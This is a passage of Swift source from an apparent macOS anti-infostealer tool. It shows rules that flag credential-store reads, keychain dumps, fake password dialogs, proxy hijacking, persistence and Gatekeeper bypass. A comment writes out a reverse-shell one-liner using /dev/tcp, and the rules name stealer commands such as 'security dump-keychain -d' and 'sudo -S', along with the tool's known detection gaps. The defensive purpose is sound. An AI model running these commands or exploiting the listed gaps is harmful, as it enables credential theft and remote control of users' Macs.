        if let c = event["clone"] as? [String: Any], let src = path(c["source"]) { return (src, src) }
        if let l = event["link"] as? [String: Any], let src = path(l["source"]) { return (src, nil) }
        return nil
    }

    static func renamedTo(_ r: [String: Any]) -> String? {
        func path(_ v: Any?) -> String? { (v as? [String: Any])?["path"] as? String }
        let d = r["destination"] as? [String: Any], new = d?["new_path"] as? [String: Any]
        return path(d?["existing_file"]) ?? path(new?["dir"]).map { $0 + "/" + (new?["filename"] as? String ?? "") } ?? firstPath(d)
    }

    /// What moving `src` puts under another name: the file itself, or for a folder, a decoy, guarded file or browser store in it.
    func exposed(_ src: String, holder: String?) -> [String] {
        let dir = src.hasSuffix("/") ? src : src + "/", home = cfg.home.hasSuffix("/") ? cfg.home : cfg.home + "/"
        var out = [src]
        if let d = cfg.decoys.first(where: { $0.hasPrefix(dir) }) { out.append(d) }
        if let g = cfg.guards.first(where: { $0.root.hasPrefix(dir) }) { out.append(g.root) }
        for s in Self.stores {
            let root = home + s.root
            if root.hasPrefix(dir) { out.append(root + (root.hasSuffix("/") ? "" : "/") + "Login Data") }  // a folder above the store
            else if src.hasPrefix(root), let holder,                                                       // a profile inside it
                    ["Login Data", "Cookies", "Web Data", "logins.json", "key4.db", "cookies.sqlite"].contains(where: { exists(holder + "/" + $0) }) {
                out.append(dir + "Login Data")
            }
        }
        return out
    }

    /// Folders that hold a decoy, a guarded file or a browser store, below the everyday folders: moving one moves what's in it.
    var everyday: Set<String> {
        let home = cfg.home.hasSuffix("/") ? String(cfg.home.dropLast()) : cfg.home
        return Set(["", "/Library", "/Library/Application Support", "/Library/Containers", "/Library/Group Containers",
                    "/Documents", "/Desktop", "/Downloads"].map { home + $0 })
    }
    var holders: [String] {
        let home = cfg.home.hasSuffix("/") ? String(cfg.home.dropLast()) : cfg.home
        let everyday = everyday
        var out = Set<String>()
        for p in Array(cfg.decoys) + cfg.guards.map(\.root) + Self.stores.map({ home + "/" + $0.root }) {
            var dir = p.hasSuffix("/") ? String(p.dropLast()) : (p as NSString).deletingLastPathComponent
            while dir.hasPrefix(home + "/"), !everyday.contains(dir) { out.insert(dir); dir = (dir as NSString).deletingLastPathComponent }
        }
        return out.sorted()
    }

    /// Apple's background services from the sealed system, which may read anything. Never Apple's command-line tools in
    /// /bin and /usr/bin, which a script can drive, and not Apple's apps that AppleScript can drive, such as Finder, within
    /// ten minutes of osascript.
    func appleService(_ p: Proc) -> Bool { Self.service(p) && !driven(p) }

    /// Whether osascript ran in the last ten minutes and can be making this Apple app read or write for it.
    func driven(_ p: Proc) -> Bool { Date().timeIntervalSince(lastAppleScript) < 600 && drivable(p.exe) }

    /// Whether AppleScript can make the app `exe` runs in read a file for it: Finder, System Events and Script Editor; an
    /// app with a scripting dictionary; or one that takes documents, since every app answers the open-documents event,
    /// dictionary or not, and reads what it's handed. Not one with neither, such as WiFiAgent or LinkedNotesUIService: told
    /// to open a file, it has nothing to open it with, and nothing would hand the script what it read. They read your
    /// keychain and notes for themselves, and were frozen for it after any script. From the bundle's own Info.plist, in the
    /// sealed system or Safari's Cryptex, read once; one that can't be read counts as drivable.
    // Limit: an app that takes opened files in code without declaring document types, or answers raw Apple events of its
    // own, passes. So does an app clicked through with GUI scripting, which needs Accessibility permission.
    func drivable(_ exe: String) -> Bool {
        guard exe.contains(".app/") else { return false }
        if ["/Finder.app/", "/System Events.app/", "/Script Editor.app/"].contains(where: exe.contains) { return true }
        guard let r = exe.range(of: "/Contents/MacOS/", options: .backwards) else { return true }
        let bundle = String(exe[..<r.lowerBound])
        if let known = drivableBundles[bundle] { return known }
        let info = bundleInfo(bundle), on = info?["NSAppleScriptEnabled"]
        let yes = info == nil || on as? Bool == true || ["yes", "true"].contains((on as? String)?.lowercased())
            || (info?["OSAScriptingDefinition"] as? String)?.isEmpty == false || (info?["CFBundleDocumentTypes"] as? [Any])?.isEmpty == false
        drivableBundles[bundle] = yes
        return yes
    }

    /// One of macOS's own services: from the sealed system and started by launchd itself, not a tool there that a script
    /// ran (or started and left for launchd to adopt). Not the file servers, which read for whoever logged in to them
    /// (sftp-server under ssh, Apache, SMB), and not Script Editor, which runs whatever script it was handed.
    // Limit: sshd-session (started by sshd) is let through for the keys it checks at login, so `internal-sftp` reads as it.
    static func service(_ p: Proc) -> Bool {
        p.platform && (p.origin == 1 || p.name == "sshd-session") && Self.sealedRoots.contains(where: p.exe.hasPrefix)
            && !Self.stealerTools.contains(p.name) && !Self.fileServers.contains(p.name) && !Self.scriptHost(p)
    }

    func onOpen(_ p: Proc, _ opened: String) -> Verdict? {
        let path = Self.inHome(opened, home: cfg.home)
        // Deadfall's own app reads the keychain for the keys you saved in it. Catching that froze the app every half minute.
        // Only the one in Applications that root keeps locked: a copy anywhere else, anything running as you could replace.
        let ownLocked = ours(p) && (p.exe == selfExe || cfg.app.hasPrefix("/Applications/"))
        guard !isTrustedIndexer(p), !ownLocked, !cfg.trusted.contains(where: { $0.matches(p) }) else { return nil }
        if cfg.decoys.contains(path) {
            // One of macOS's own services that launchd started: something may have asked it to open the file (spctl, Quick Look).
            // Freezing a system service can hang the Mac, so that's an alert, not a freeze.
            let service = Self.service(p)
            // Another security tool's scanner, running as root with a developer's signature, checks files as they're opened:
            // freezing it can stall whatever waits on its answers. An alert says what read the bait.
            let scanner = p.esClient && p.euid == 0 && !p.teamID.isEmpty
            return Verdict(rule: "decoy", severity: .critical, title: "\(p.name) took the bait",
                           detail: "It opened a decoy that nothing legitimate on this Mac uses. Infostealers sweep this exact location."
                               + (service ? " It's part of macOS, so Deadfall didn't freeze it; something may have asked it to open the file." : "")
                               + (scanner ? " It's another security tool's scanner, so Deadfall didn't freeze it." : ""),
                           freeze: !service && !scanner, target: path)
        }
        let home = cfg.home.hasSuffix("/") ? cfg.home : cfg.home + "/"
        for s in Self.stores where path.hasPrefix(home + s.root) && Self.credentialFiles.contains(where: path.contains) {
            // The browser itself, or another browser importing your passwords and cookies: its own app, by its own developer.
            // Not anything else that developer signs: Microsoft's VS Code, whose extensions run inside it, reading Edge's
            // cookies, or Google Drive reading Chrome's.
            if Self.stores.contains(where: { o in Self.inApp(p.exe, o) && (o.teams.contains(p.teamID) || (o.ownSigned && o.label == s.label && !p.teamID.isEmpty)) }) { return nil }
            // Unless you guarded the folder too: then your guard, which is stricter, decides.
            if s.anySigned && !p.teamID.isEmpty && !Self.interpreter(p) {
                if cfg.guards.contains(where: { path == $0.root || ($0.root.hasSuffix("/") && path.hasPrefix($0.root)) }) { break }
                return nil
            }
            // Local State lists the browser's profiles. On a Mac it holds no key (that's in your keychain), and apps that
            // connect to your browser read it to find them. A signed app may; a script or an unsigned program may not.
            if path.hasSuffix("/Local State") && !p.teamID.isEmpty { return nil }
            // Apple's background services and Safari itself, never Apple's command-line tools in /bin and /usr/bin:
            // dd, head or xxd copy a password database as well as cp does, and a script can use any of them.
            if appleService(p) || (p.platform && !Self.stealerTools.contains(p.name) && p.exe.hasPrefix(s.app + ".app/")) { return nil }
            // Safari itself, from the Cryptex macOS runs it from now (/Applications/Safari.app links there). Only its own
            // program by its signature: SafariForWebKitDevelopment beside it loads outside code by design.
            if s.label == "Safari", p.platform, p.signingID == "com.apple.Safari", p.exe == Self.cryptex + "/Applications/Safari.app/Contents/MacOS/Safari" { return nil }
            return Verdict(rule: s.rule, severity: .critical, title: "\(p.name) read your \(s.label) \(s.what)",
                           detail: "\(p.exe) opened \(path). Only \(s.label) itself should read it" + (s.anySigned ? ", or an app you installed." : "."),
                           freeze: true, target: path)
        }
        for g in cfg.guards where path == g.root || (g.root.hasSuffix("/") && path.hasPrefix(g.root)) {
            if appleService(p) { return nil }
            if g.apps.contains(where: { $0.matches(p) }) { return nil }
            // Limit: so a stealer signed with a Developer ID copies your keychain unseen; an open can't tell that from an app
            // using its own saved passwords. It's caught at its next read of a browser's store, which takes the browser's own.
            if g.anySigned && !p.teamID.isEmpty && !Self.interpreter(p) { return nil }
            if path.hasPrefix(home + "Library/Keychains/"), Self.securityShows(p) { return nil }
            // Apple's own keychain users in /usr/bin, by their signature in the sealed system: codesign looking up your
            // signing identity, ssh and ssh-agent your saved key passwords. None of them can copy the file out.
            if path.hasPrefix(home + "Library/Keychains/"), p.platform, sealed(p.exe), Self.keychainClients.contains(p.signingID) { return nil }
            let who = g.apps.isEmpty ? (g.anySigned ? "signed apps and Apple's own services" : "Apple's own services")
                                     : g.apps.map { (($0.path as NSString).lastPathComponent as NSString).deletingPathExtension }.joined(separator: ", ")
            return Verdict(rule: "guarded-file", severity: .critical, title: "\(p.name) read your \(g.label)",
                           detail: "\(p.exe) opened \(path). You guarded it so only \(who) may read it.", freeze: true, target: path)
        }
        return nil
    }

    /// `caged`: it runs in the Cage, where downloads are run on purpose.
    func onExec(_ t: Proc, _ args: [String], script: String? = nil, cwd: String = "", by: String = "", caged: Bool = false) -> Verdict? {
        let a = args.dropFirst().joined(separator: " ")
        let al = a.lowercased()
        func hit(_ rule: String, _ sev: Severity, _ title: String, _ detail: String, freeze: Bool) -> Verdict {
            Verdict(rule: rule, severity: sev, title: title, detail: detail, freeze: freeze, target: t.exe)
        }
        if Self.minerNames.contains(t.name.lowercased()) || Self.minerArgs(args) {
            return hit("crypto-miner", .high, "A crypto miner started",
                       "\(t.name) started with crypto-mining settings. Miners burn your CPU and battery to earn money for someone else.", freeze: true)
        }
        if let what = Self.backupWipe(t, args) {
            // You at a Terminal prompt, or an app you trust (a backup tool managing its own snapshots), may.
            // A signature is read only for a program where a trusted app lives, once: checking one hashes the whole program.
            let up = ancestry(t.ppid)
            if Self.typedByYou(t, up) || up.contains(where: { a in
                guard cfg.trusted.contains(where: { $0.covers(a.exe) }) else { return false }
                let signed = Proc(pid: a.pid, exe: a.exe, teamID: signedBy(a.exe) ?? "")
                return cfg.trusted.contains { $0.matches(signed) }
            }) {
                return nil
            }
            return hit("backup-wipe", .critical, "Something is deleting your backups",
                       "\(what) was run by \(up.first?.name ?? "a program"), not typed by you at a prompt. Ransomware removes Time Machine backups and snapshots before it encrypts your files.",
                       freeze: true)
        }
        // A browser started with its debugging port open, or an extension loaded from a folder, on your own profile: whatever
        // connects, or the extension, reads every cookie, decrypted. Test tools (Puppeteer, Playwright, an editor's debugger)
        // give it a profile of their own; your profile under another name (a link to it) is still yours.
        func ownProfile(_ s: Store) -> Bool {
            guard let d = args.last(where: { $0.hasPrefix("--user-data-dir=") })?.dropFirst(16), !d.isEmpty else { return true }
            let p = d.hasPrefix("/") ? String(d) : cwd + "/" + d
            guard let real = bounded(0.3, gate: profileFree, { realpath(p, nil).map { r in defer { free(r) }; return String(cString: r) } ?? p }) else { return true }
            return Self.inHome(real, home: cfg.home).hasPrefix((cfg.home.hasSuffix("/") ? cfg.home : cfg.home + "/") + s.root)
        }
        if let app = Self.appName(t.exe), let s = Self.stores.first(where: { $0.rule == "browser-credentials" && Self.inApp(t.exe, $0) }),
           let flag = args.first(where: { ["--remote-debugging-p", "--load-extension", "--disable-extensions-except"].contains(where: $0.hasPrefix) }),
           ownProfile(s), !Self.typedByYou(t, ancestry(t.ppid)) {
            if !flag.hasPrefix("--remote-debugging-p") {
                return hit("browser-credentials", .high, "\(app) was started with an extension from a folder",
                           "Something started \(app) with an extension loaded from a folder into your own profile, not installed from a store. An extension can read every cookie, already decrypted. It's paused: end it unless you're building that extension yourself.", freeze: true)
            }
            return hit("browser-credentials", .high, "\(app) was started with remote control on",
                       "Something started \(app) with its debugging port open on your own profile. Whatever connects to it can read every cookie and saved password, already decrypted. It's paused: end it unless you started it this way yourself.", freeze: true)
        }
        switch t.tool {
        case "osascript":
            // Spaces, quotes and joins taken out, so `display  dialog`, «event sysodlog» with «class htxt», JavaScript's
            // displayDialog and run script "disp" & "lay dialog …" all read the same.
            let flat = String(String.UnicodeScalarView(al.unicodeScalars.filter { !Self.joins.contains($0) }))
            // Only a dialog with a field to type in (default answer, «class dtxt»): a notice that your password expires can't take one.
            // A script file (Banshee writes its dialog to /tmp/tempAppleScript and runs that) counts only with a hidden answer:
            // a long script says "password" for many reasons.
            lazy var file = Self.osaScript(args, cwd: cwd, euid: t.euid).map { String(String.UnicodeScalarView($0.unicodeScalars.filter { !Self.joins.contains($0) })) } ?? ""
            if (has(flat, "displaydialog") || has(flat, "sysodlog")) && (has(flat, "hiddenanswer") || has(flat, "htxt") || has(flat, "password"))
                && (has(flat, "defaultanswer") || has(flat, "dtxt"))
                || (has(file, "displaydialog") || has(file, "sysodlog")) && (has(file, "hiddenanswer") || has(file, "htxt"))
                && (has(file, "defaultanswer") || has(file, "dtxt")) {
                return hit("fake-password-prompt", .critical, "A script is asking for your password",
                           "osascript is showing a password dialog. Infostealers use this to capture your login password.", freeze: true)
            }
            // One you seem to have typed is reported, not frozen: a script of yours on a disk slow to wake. Only reported,
            // since a stealer can look typed (job control in a pty). Limit: automation running a script on such a disk is frozen.
            if file == Self.unreadScript {
                let typed = Self.typedByYou(t, ancestry(t.ppid))
                return hit("fake-password-prompt", typed ? .medium : .high, "A script Deadfall couldn't read is running",
                           "osascript is running a script while Deadfall's last read of one is stuck. Stealers stall the check this way to show a password dialog unseen. If you didn't start it, end it.", freeze: !typed)
            }
            if ["applicationfinder", "appfinder", "com.apple.finder"].contains(where: { has(flat, $0) }) && has(flat, "duplicate") {
                return hit("finder-file-grab", .high, "A script is copying your files through Finder",
                           "osascript is telling Finder to duplicate files, the way file-grabbing stealers collect documents.", freeze: true)
            }
            if ["applicationnotes", "appnotes", "com.apple.notes"].contains(where: { has(flat, $0) }),
               ["bodyof", "plaintextof", ".body", ".plaintext", "everynote", "notesof", "attachment"].contains(where: { has(flat, $0) }),
               !Self.typedByYou(t, ancestry(t.ppid)) {
                return hit("notes-grab", .high, "A script is reading your notes",
                           "osascript is asking Notes for the text of your notes, the way stealers collect them: people keep passwords and recovery phrases there.", freeze: true)
            }
        case "dscl":
            // dscl . -authonly <user> <password>, or any command with -P <password>: either tests it.
            // An app you trust, pinned to its developer, may when it ran dscl itself (a managed Mac's agent syncing your
            // password). Not further up: then anything it started could test passwords under its name.
            if al.contains("authonly") || args.contains("-P"), !(ancestry(t.ppid).first.map { a in cfg.trusted.contains {
                $0.covers(a.exe) && !["", "*"].contains($0.team) && $0.matches(Proc(pid: a.pid, exe: a.exe, teamID: signedBy(a.exe) ?? ""))
            } } ?? false) {
                return hit("password-check", .critical, "A program is testing your login password",
                           "dscl was given your password to check. Stealers use it to confirm a captured password before using it.", freeze: true)
            }
        case "sudo":
            // sudo -S reads the password from its input. Without a terminal, that's a script holding your password: how
            // stealers check one they captured, or use it.
            if !t.tty, Self.sudoFlags(Array(args.dropFirst())).contains(where: { $0 == "--stdin" || (!$0.hasPrefix("--") && $0.contains("S")) }) {
                return hit("password-check", .critical, "A script is using your password",
                           "sudo -S was given your password through a pipe, not typed at a prompt. Stealers use it to check a captured password, or to run things as root with it.", freeze: true)
            }
        case "security":
            let verb = Self.securityVerb(Array(args.dropFirst()))
            let words = args.dropFirst().map { $0.lowercased() }
            let names = zip(words, words.dropFirst()).filter { ["-a", "-s", "-l", "-d", "-wa", "-ws", "-gs", "-ga"].contains($0.0) }.map(\.1)
            if verb.hasPrefix("find-") && verb.hasSuffix("-password")
                && (al.contains("safe storage") || names.contains(where: Self.browserKeys.contains)) {
                return hit("browser-key", .critical, "A program asked for your browser's encryption key",
                           "The Safe Storage key decrypts saved browser passwords and cookies.", freeze: true)
            }
            if verb == "set-generic-password-partition-list" && (al.contains("safe storage") || names.contains(where: Self.browserKeys.contains)) {
                return hit("browser-key", .critical, "A program opened your browser's encryption key to other programs",
                           "security set-generic-password-partition-list was given your password so the Safe Storage key can be read without asking you. Stealers do this before decrypting saved browser passwords.", freeze: true)
            }
            if verb == "dump-keychain" && words.contains(where: { $0.hasPrefix("-") && $0.contains("d") }) {
                return hit("browser-key", .critical, "A program asked for every secret in your keychain",
                           "security dump-keychain -d prints every saved password once you click Allow. Stealers ask over and over until you do.", freeze: true)
            }
            // security -i reads its commands from its input: without a terminal, a script is hiding what it asks for.
            if verb.isEmpty && words.contains(where: { $0.hasPrefix("-") && !$0.hasPrefix("--") && $0.contains("i") }) && !t.tty {
                return hit("browser-key", .high, "A script is feeding commands to the keychain tool",
                           "security -i is reading commands from a script, so what it asks the keychain for doesn't show. It's paused: end it unless you know the script.", freeze: true)
            }
            if ["add-trusted-cert", "trust-settings-import"].contains(verb) {
                lastNetworkCommand = Date()
                let up = ancestry(t.ppid)
                return hit("traffic-hijack", Self.typedByYou(t, up) ? .low : .high, "A certificate is being made trusted",
                           "\(up.first?.name ?? "A program") ran security \(verb). Whoever holds a trusted certificate's key can read and change your encrypted web traffic. If you didn't just set up a developer tool such as mkcert, remove it in Keychain Access.",
                           freeze: false)
            }
        case "networksetup":
            let lower = args.dropFirst().map { $0.lowercased() }
            let sets: Set = ["-setwebproxy", "-setsecurewebproxy", "-setsocksfirewallproxy", "-setautoproxyurl", "-setftpproxy", "-setstreamingproxy", "-setgopherproxy"]
            let switches: Set = ["-setwebproxystate", "-setsecurewebproxystate", "-setsocksfirewallproxystate", "-setautoproxystate", "-setproxyautodiscovery"]
            let proxy = lower.contains(where: sets.contains) || (lower.contains(where: switches.contains) && lower.last == "on")
            if proxy || (lower.contains("-setdnsservers") && lower.last != "empty") {
                lastNetworkCommand = Date()
                let up = ancestry(t.ppid)
                return hit("traffic-hijack", Self.typedByYou(t, up) ? .low : proxy ? .high : .medium,
                           proxy ? "Your Mac's proxy settings are being changed" : "Your Mac's DNS servers are being changed",
                           "\(up.first?.name ?? "A program") ran networksetup \(masked(Array(args.dropFirst())).joined(separator: " ")). " + (proxy
                            ? "A proxy sees everything this Mac sends and receives on the web; adware and spyware set one to read or change it. If you didn't set it up, turn it off in System Settings, Network, Details, Proxies."
                            : "Whoever runs a DNS server decides which website each name leads to. If you didn't change it, set it back in System Settings, Network, Details, DNS."),
                           freeze: false)
            }
        case "profiles":
            if args.dropFirst().contains(where: { ["install", "-i"].contains($0.lowercased()) }) {
                return hit("traffic-hijack", .medium, "A configuration profile is being installed",
                           "\(ancestry(t.ppid).first?.name ?? "A program") ran profiles to install one. A profile can route your traffic through a proxy, make a certificate trusted and lock settings. macOS asks you to approve it in System Settings: only do so if you know where it came from.",
                           freeze: false)
            }
        case "curl":
            let home = cfg.home.hasSuffix("/") ? cfg.home : cfg.home + "/"
            let files = Self.uploads(Array(args.dropFirst())).map({ Loader.real($0.hasPrefix("/") ? $0 : cwd + "/" + $0) })
            let staged = files.first { f in ["/private/tmp/", "/private/var/tmp/", "/private/var/folders/", "/Users/Shared/", home + "."].contains(where: f.hasPrefix) }
            if let file = staged ?? files.first(where: { f in
                [".zip", ".tar", ".gz", ".tgz", ".7z", ".rar", ".xz", ".bz2", ".zst", ".dmg", ".aar"].contains(where: f.lowercased().hasSuffix)
            }) {
                // An archive of yours outside those folders, sent by you at a prompt (a release, a report for support), is
                // only an alert.
                return hit("archive-upload", .high, "A packed archive is being uploaded",
                           "curl is sending \(file), a common last step of data theft: stealers pack what they took in a temporary or hidden folder.",
                           freeze: staged != nil || !Self.typedByYou(t, ancestry(t.ppid)))
            }
        case "open":
            // open -a SomeApp <decoy, store or guarded file>: the app reads it for whoever asked, and would be caught in its
            // place. Whoever asked is caught instead, before the app reads it, unless that's you at a prompt. A folder that
            // holds one counts (Archive Utility packs what's in it), but not your home or the everyday folders in it.
            // Limit: an app asked in-process (NSWorkspace, Launch Services) still reads it as itself.
            // Every word that isn't an option, and every word after the first one or after "--" (POSIXLY_CORRECT, which the
            // helper can't see, makes open stop reading options there). Also what open hands the app as input or output
            // (-i, -o, -E, --stdin, --stdout, --stderr, run together as in -giPATH or given as --stdin=PATH: opened for it), and
            // the path a file: URL names. Nothing is left out, so no spelling of open's options can hide a path; the cost is
            // that an app's name after -a is checked as a path too. Not / and /Users, which hold everything.
            var operands: [String] = [], next = false, ended = false
            for w in args.dropFirst() {
                if next || ended || !w.hasPrefix("-") || !operands.isEmpty { operands.append(w); next = false; continue }
                if w == "--" { ended = true; continue }
                if let eq = w.firstIndex(of: "=") { operands.append(String(w[w.index(after: eq)...])) }
                if w.hasPrefix("--") {
                    let name = w.dropFirst(2).prefix { $0 != "=" }
                    next = !w.contains("=") && !name.isEmpty && ["stdin", "stdout", "stderr", "url"].contains { $0.hasPrefix(name) }
                } else {
                    for (k, c) in w.utf8.dropFirst().enumerated() where "absEiou-".utf8.contains(c) {
                        if "iouE".utf8.contains(c) {
                            let value = String(decoding: w.utf8.dropFirst(k + 2), as: UTF8.self)
                            if value.isEmpty { next = true } else { operands.append(value) }
                        }
                        break
                    }
                }
            }
            operands += operands.filter { $0.lowercased().hasPrefix("file:") }.compactMap { URL(string: $0)?.path }
            let everyday = everyday.union(["/", "/Users", ((cfg.home as NSString).standardizingPath as NSString).deletingLastPathComponent])
            if let v = operands.lazy.map({ settled($0.hasPrefix("/") ? $0 : cwd + "/" + $0) })
                .filter({ !everyday.contains($0) }).flatMap({ self.exposed($0, holder: $0) }).compactMap({ self.onOpen(t, $0) }).first,
               !Self.typedByYou(t, ancestry(t.ppid)) { return v }
        case "killall", "pkill":
            if a.contains("Terminal") {
                return hit("terminal-killed", .medium, "A script closed Terminal",
                           "Malicious install commands often close Terminal to hide what ran.", freeze: false)
            }
        case "spctl":
            if al.contains("master-disable") || al.contains("global-disable") {
                return hit("gatekeeper-off", .high, "Gatekeeper is being turned off",
                           "Turning off Gatekeeper lets unsigned apps run without warning.", freeze: false)
            }
        case "tccutil":
            // Every privacy choice wiped at once, by a script: stealers do it to ask again for what they trick you into allowing.
            // Not one app's (tccutil reset All com.example.app), a routine step for developers and managed Macs.
            if args.dropFirst().map({ $0.lowercased() }) == ["reset", "all"], case let up = ancestry(t.ppid), !Self.typedByYou(t, up) {
                return hit("permission", .medium, "A script wiped your privacy choices",
                           "\(up.first?.name ?? "A program") ran tccutil reset All, which takes back every permission you gave or refused in Privacy & Security. Malware does this to ask again for access, such as control of Finder, that it tricks you into allowing. Be careful with the permission prompts that follow.", freeze: false)
            }
        case "xattr":
            // Taking the download mark off (xattr -c, -cr, -d com.apple.quarantine) is how a script gets past Gatekeeper.
            // Deadfall still treats those files as downloads when they run.
            let flags = args.dropFirst().filter { $0.hasPrefix("-") }.joined()
            if flags.contains("c") || (flags.contains("d") && al.contains("com.apple.quarantine")) {
                let up = ancestry(t.ppid)
                let files = args.dropFirst().filter { !$0.hasPrefix("-") && $0 != "com.apple.quarantine" }
                    .map { Loader.real(settled($0.hasPrefix("/") ? $0 : cwd + "/" + $0)) }     // xattr -cr . or ./App.app
                if !Self.typedByYou(t, up) {
                    chains.stripped(files, Date())
                    return hit("gatekeeper-off", .medium, "A script removed the download mark from a file",
                               "\(up.first?.name ?? "A program") ran xattr on \(files.first ?? "a file"). Without the mark, macOS doesn't check a download before it opens; Deadfall still asks before it first runs.", freeze: false)
                }
                // Typed, as cracked apps' instructions say (xattr -cr /Applications/App.app): an app there, or in Downloads, still asks
                // before it first runs, for an hour. Not your projects or drives: xattr -cr is how codesign's "detritus" error is fixed.
                chains.stripped(files.filter { ["/Applications/", homeDir + "Downloads/"].contains(where: $0.hasPrefix) }, Date(), for: 3600)
            }
        case "launchctl":
            // A job made without a file in a startup folder (submit), or loaded from somewhere else: the startup items
            // check never sees one.
            let words = Array(args.dropFirst())
            let home = cfg.home.hasSuffix("/") ? cfg.home : cfg.home + "/"
            let watched = [home + "Library/LaunchAgents/", "/Library/LaunchAgents/", "/Library/LaunchDaemons/", "/System/"]
            if let verb = words.first, ["submit", "bootstrap", "load"].contains(verb),
               verb == "submit" || words.contains(where: { $0.hasSuffix(".plist") && !watched.contains(where: Loader.real($0.hasPrefix("/") ? $0 : cwd + "/" + $0).hasPrefix) }) {
                let up = ancestry(t.ppid)
                return hit("persistence", Self.typedByYou(t, up) ? .low : .high, "Something was set to run in the background",
                           "\(up.first?.name ?? "A program") ran launchctl \(masked(words).joined(separator: " ").prefix(200)). It starts a background job from outside the usual startup folders, where the Startup page doesn't list it.", freeze: false)
            }
        case "sh", "bash", "zsh", "dash", "ksh":
            // bash -i >& /dev/tcp/host/port 0>&1, sh <&196 on exec 196<>/dev/tcp/…, a read loop running what arrives: a shell whose
            // input is a connection. Not a port check (</dev/tcp/localhost/5432), nor an HTTP request written to one and read back.
            if has(al, "/dev/tcp/") || has(al, "/dev/udp/"), Mask.hits(Self.reverseRE, al) {
                return hit("reverse-shell", .high, "A shell was connected to another computer",
                           "\(t.name) was started with its input and output on a network connection, a reverse shell: whoever is at the other end types commands on this Mac. It's paused: end it unless you set this up yourself.", freeze: true)
            }
            let fetches = has(al, "curl") || has(al, "wget")
            let piped = Mask.hits(Self.pipedRE, al), decoded = Mask.hits(Self.base64RE, al)
            // Since macOS warns about commands pasted into Terminal, fake "fix your Mac" pages open Script Editor instead, with
            // the script filled in: do shell script runs it through sh -c.
            if !caged, args.contains("-c"), (fetches || decoded || has(al, "osascript")), let host = ancestry(t.ppid).first, Self.scriptHost(host) {
                return hit("script-editor", .high, "A script in \(host.name) is downloading something",
                           "\(host.name) ran “\(masked(Array(args.dropFirst(2))).joined(separator: " ").prefix(200))”. Fake CAPTCHA and “fix your Mac” pages open Script Editor with a script ready to run, because macOS now warns about commands pasted into Terminal. It's paused: end it unless you wrote this script yourself.",
                           freeze: true)
            }
            if args.contains("-c") && piped && (fetches || decoded),
               case let s = Loader.scan(args.firstIndex(where: Loader.isDashC).flatMap { $0 + 1 < args.count ? args[$0 + 1] : nil } ?? a),
               s.fetches.isEmpty || s.fetches.contains(where: { !$0.official }) {
                return hit("pipe-to-shell", .medium, "A downloaded script was piped straight into a shell",
                           "Paste-this-into-Terminal attacks run this way. If you didn't just run an installer, end it.", freeze: false)
            }
        default: break
        }
        // The "drag this into Terminal" trick: a shell running a script that came on a downloaded disk image.
        // `sh install` names the script relative to where you are, and /Volumes takes any case: the path as the disk sees it.
        if !caged, t.platform, Self.shells.contains(t.tool), let op = script ?? Loader.operand(args) {
            var file = settled(op.hasPrefix("/") ? op : cwd + "/" + op)
            if file.lowercased().hasPrefix("/volumes/") { file = "/Volumes/" + file.dropFirst(9) }
            // A disk that stopped answering: whether macOS mounted it quarantined, from its table of mounts.
            let (q, f) = (quarantined, file)
            if file.hasPrefix("/Volumes/"), bounded(0.3, gate: xattrFree, { q(f) }) ?? mountQuarantined(f) || chains.wasStripped(file, Date()),
               let place = Self.downloadPlace(file, home: cfg.home) {
                return hit("disk-image-script", .high, "A script from \(place) is running",
                           "\(t.name) is running \(file). Disk images that tell you to drag a file into Terminal use this to get past Gatekeeper. If you didn't mean to run it, end it.", freeze: true)
            }
        }
        // First run: a downloaded program (quarantined) that names no developer, or one from Downloads, a disk image or
        // App Translocation that Apple never checked, waits for you. Anywhere else (dragged to Applications, saved to the
        // Desktop) only the ones with no developer count: an old unnotarized app you use daily shouldn't stop. A helper
        // the app itself starts from inside its bundle runs: you already let the app run.
        // Limit: not quarantined means made on this Mac (any build in Downloads) or fetched by a tool like curl; the
        // loader rule joins a fetch run right after it, a curl download you run later is yours.
        // An app whose main program is a script, or a script in a download, runs under one of Apple's interpreters: then the
        // script is the program, and the app around it says who signed it.
        let file = script ?? t.exe
        let app = script.flatMap { s in s.range(of: ".app/Contents/MacOS/").map { String(s[..<$0.lowerBound]) + ".app" } }
        if !caged, script.map({ app != nil || Self.downloadPlace($0, home: cfg.home) != nil }) ?? !t.platform,
           !isApp(t), !Self.sameApp(file, by), t.cdhash.isEmpty || !cfg.approved.contains(t.cdhash), quarantined(file) || chains.wasStripped(file, Date()) {
            let team = script == nil ? t.teamID : app.map(Self.team(of:)) ?? ""
            if let place = Self.downloadPlace(file, home: cfg.home) ?? (team.isEmpty ? "a download" : nil), team.isEmpty || !notarized(app ?? file) {
                var v = hit("first-run", .high, "A new program from \(place) wants to run",
                            (team.isEmpty ? "It isn't from an identified developer. " : "Deadfall couldn't confirm Apple checked it for malware. ") + "\(file) is paused until you decide. Let it continue if you meant to open it"
                            + (t.cdhash.isEmpty ? "; it has no signature to remember, so Deadfall asks each time it starts." : ", and Deadfall remembers this build."), freeze: true)
                v.target = file
                return v
            }
        }
        // A script an interpreter runs from /Users/Shared, or hidden straight in your home: JokerSpy's python3 /Users/Shared/sh.py,
        // InvisibleFerret's python3 ~/.npl. Apple's python3 is signed; the script is the program. Not /tmp, where every package's
        // install scripts run.
        if Self.interpreter(t), let op = script ?? Loader.operand(args), op.hasPrefix("/"),
           script != nil || args.dropFirst().firstIndex(of: op).map({ !args[$0 - 1].hasPrefix("--") }) == true {     // not bash --rcfile's file
            let file = settled(op), name = (file as NSString).lastPathComponent
            let shared = file.hasPrefix("/Users/Shared/")
            if name.hasPrefix("."), shared || (file as NSString).deletingLastPathComponent == cfg.home, !Self.typedByYou(t, ancestry(t.ppid)) {
                var v = hit("hidden-home-binary", .high, "Hidden script started from \(shared ? "a shared folder" : "your home folder")",
                            "\(t.name) is running \(file), a hidden script in a place backdoors hide.", freeze: true)
                v.target = file
                return v
            }
            if shared {
                var v = hit("unsigned-temp", .medium, "Script started from a shared folder", "\(t.name) is running \(file), from a folder any process can write to.", freeze: false)
                v.target = file
                return v
            }
        }
        // Unsigned code (no developer identity) launched from shared or hidden places.
        if !t.platform && t.teamID.isEmpty {
            if Self.sharedRoot(t.exe) != nil {
                // KandyKorn's /Users/Shared/.sld. A hidden folder isn't enough: Rust's tempfile makes /tmp/.tmpAbC12 for tests.
                if t.name.hasPrefix(".") {
                    return hit("hidden-home-binary", .high, "Hidden program started from a shared folder",
                               "\(t.exe) is a hidden, unsigned program in a folder any process can write to, where backdoors' loaders hide.", freeze: true)
                }
                return hit("unsigned-temp", .medium, "Unsigned program started from a shared folder",
